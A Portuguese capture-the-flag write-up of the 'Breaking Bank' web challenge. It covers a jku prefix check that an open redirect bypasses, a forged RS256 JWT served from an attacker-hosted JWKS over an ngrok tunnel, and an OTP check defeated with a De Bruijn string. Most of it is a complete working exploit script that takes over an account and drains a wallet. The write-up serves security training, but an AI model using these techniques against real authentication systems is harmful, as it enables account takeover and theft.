# Challenge - Breaking Bank

**Categoria:** Web
**Dificuldade:** Easy
**Vulnerabilidade:** JWT `jku` Validation Bypass (SSRF via Open Redirect) → Account Takeover

## 1. Análise do código-fonte

Neste challenge também temos acesso ao código-fonte da aplicação. A autenticação é feita via JWT assinado com RS256, mas a chave pública usada pra validar a assinatura não é fixa no servidor — ela é buscada dinamicamente a partir do header `jku` do próprio token:

```javascript
export const verifyToken = async (token) => {
    const { kid, jku } = decodedHeader.header;

    // TODO: is this secure enough?
    if (!jku.startsWith('http://127.0.0.1:1337/')) {
        throw new Error('Invalid token: jku claim does not start with http://127.0.0.1:1337/');
    }

    if (kid !== KEY_ID) {
        return new Error('Invalid token: kid does not match the expected key ID');
    }

    const response = await axios.get(jku);
    const jwk = response.data.keys.find((key) => key.kid === kid);
    const publicKey = jwkToPem(jwk);

    return jwt.verify(token, publicKey, { algorithms: ['RS256'] });
};
```

A validação do `jku` é só um `startsWith`, não uma checagem real de host — qualquer URL que comece com `http://127.0.0.1:1337/` passa, independente do resto do path.

Procurando algo que permita controlar o destino dessa busca sem sair desse prefixo, encontramos um open redirect público (sem autenticação) em `/api/analytics/redirect`:

```javascript
fastify.get('/redirect', async (req, reply) => {
    const { url, ref } = req.query;
    // TODO: Should we restrict the URLs we redirect users to?
    reply.header('Location', decodeURIComponent(url)).status(302).send();
});
```

Como o Axios segue redirects por padrão, um `jku` do tipo `http://127.0.0.1:1337/api/analytics/redirect?url=<URL_ATACANTE>` passa na validação do prefixo e, na hora de buscar o JWKS, acaba sendo redirecionado pro servidor do atacante — que pode devolver qualquer chave pública.

O objetivo final é esvaziar a carteira de `financial-controller@frontier-board.htb`, conta com senha aleatória (gerada no boot, nunca exposta) que detém ~51% do supply da moeda `CLCR`. A flag só é liberada quando esse saldo chega a zero:

```javascript
export const checkFinancialControllerDrained = async () => {
    const clcrBalance = balances.find((coin) => coin.symbol === 'CLCR');
    if (!clcrBalance || clcrBalance.availableBalance <= 0) {
        return { drained: true, flag: await fs.readFile('/flag.txt', 'utf-8') };
    }
    return { drained: false };
};
```

A transferência de fundos ainda exige um OTP de 4 dígitos, mas a validação também tem um bug:

```javascript
// TODO: Is this secure enough?
if (!otp.includes(validOtp)) {
    reply.status(401).send({ error: 'Invalid OTP.' });
    return;
}
```

`.includes()` em vez de `===`. Uma única string contendo todos os códigos de 4 dígitos possíveis como substring (sequência de De Bruijn, alfabeto 0-9) sempre bate, sem precisar saber o OTP real.

## 2. Exploração

Primeiro, pegamos o `kid` legítimo do servidor (rota pública, sem auth):

```bash
curl http://TARGET:PORT/.well-known/jwks.json
```

Geramos um par de chaves RSA próprio e montamos um JWKS forjado usando **esse mesmo `kid`**, hospedado via ngrok (sem VPN de laboratório nesse challenge, precisa de um host alcançável pela instância):

```bash
ngrok http 8000
```

Forjamos o token com `email: financial-controller@frontier-board.htb`, assinado com nossa chave privada, e `jku` apontando pro open redirect:

```python
redirect_url = f"http://127.0.0.1:1337/api/analytics/redirect?ref=poc&url={quote(jwks_url)}"
token = jwt.encode(
    {"email": "financial-controller@frontier-board.htb"},
    private_key_pem,
    algorithm="RS256",
    headers={"kid": kid_legitimo, "jku": redirect_url},
)
```

> O `jku` usa sempre o literal `http://127.0.0.1:1337`, nunca o IP:porta externo — é esse o valor hardcoded checado no servidor, válido do ponto de vista do `axios.get` que roda dentro do próprio container.

Com o token em mãos, consultamos o saldo da financial-controller e drenamos pra uma conta nossa, usando a sequência de De Bruijn no campo `otp`:

```python
otp = de_bruijn(10, 4)  # 10003 chars, contém todos os códigos 0000-9999

requests.post(f"{target}/api/crypto/transaction", headers=headers, json={
    "to": "mule@pwn.htb", "coin": "CLCR", "amount": saldo, "otp": otp,
})
```

Script completo da exploração:

```python
#!/usr/bin/env python3
import base64, json, threading, time, uuid
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import quote
import jwt, requests
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives import serialization

FC_EMAIL = "financial-controller@frontier-board.htb"
INTERNAL_BASE = "http://127.0.0.1:1337"

def fetch_legit_kid(target):
    return requests.get(f"{target}/.well-known/jwks.json").json()["keys"][0]["kid"]

def generate_attacker_jwks(kid):
    priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    pub = priv.public_key().public_numbers()
    b64 = lambda v: base64.urlsafe_b64encode(v.to_bytes((v.bit_length()+7)//8, "big")).rstrip(b"=").decode()
    pem = priv.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption())
    jwk = {"kty": "RSA", "n": b64(pub.n), "e": b64(pub.e), "alg": "RS256", "use": "sig", "kid": kid}
    return pem, {"keys": [jwk]}

def serve_jwks(jwks, port):
    body = json.dumps(jwks).encode()
    class H(BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200); self.send_header("Content-Type","application/json")
            self.end_headers(); self.wfile.write(body)
        def log_message(self, *a): pass
    threading.Thread(target=HTTPServer(("0.0.0.0", port), H).serve_forever, daemon=True).start()

def forge_token(jwks_url, pem, kid):
    redirect = f"{INTERNAL_BASE}/api/analytics/redirect?ref=poc&url={quote(jwks_url, safe='')}"
    return jwt.encode({"email": FC_EMAIL}, pem, algorithm="RS256", headers={"kid": kid, "jku": redirect})

def de_bruijn(k=10, n=4):
    a, seq, alphabet = [0]*k*n, [], [str(i) for i in range(k)]
    def db(t, p):
        if t > n:
            if n % p == 0: seq.extend(a[1:p+1])
        else:
            a[t] = a[t-p]; db(t+1, p)
            for j in range(a[t-p]+1, k): a[t] = j; db(t+1, t)
    db(1, 1)
    s = "".join(alphabet[i] for i in seq)
    return s + s[:n-1]

target = "http://TARGET:PORT"
jwks_url = "https://SEU_TUNNEL.ngrok-free.app/jwks.json"

kid = fetch_legit_kid(target)
pem, jwks = generate_attacker_jwks(kid)
serve_jwks(jwks, 8000)
time.sleep(0.5)

token = forge_token(jwks_url, pem, kid)
headers = {"Authorization": f"Bearer {token}"}

mule = f"mule-{uuid.uuid4().hex[:8]}@pwn.htb"
requests.post(f"{target}/api/auth/register", json={"email": mule, "password": "Password123!"})

balance = next(b for b in requests.get(f"{target}/api/crypto/balance", headers=headers).json() if b["symbol"]=="CLCR")
requests.post(f"{target}/api/crypto/transaction", headers=headers, json={
    "to": mule, "coin": "CLCR", "amount": balance["availableBalance"], "otp": de_bruijn(),
})

print(requests.get(f"{target}/api/dashboard", headers=headers).json())
```

Rodando o script, o dashboard retorna a flag:

```json
{"message":"Welcome to the Dashboard!","flag":"HTB{...}"}
```

## 3. Flag

```text
HTB{...}
```
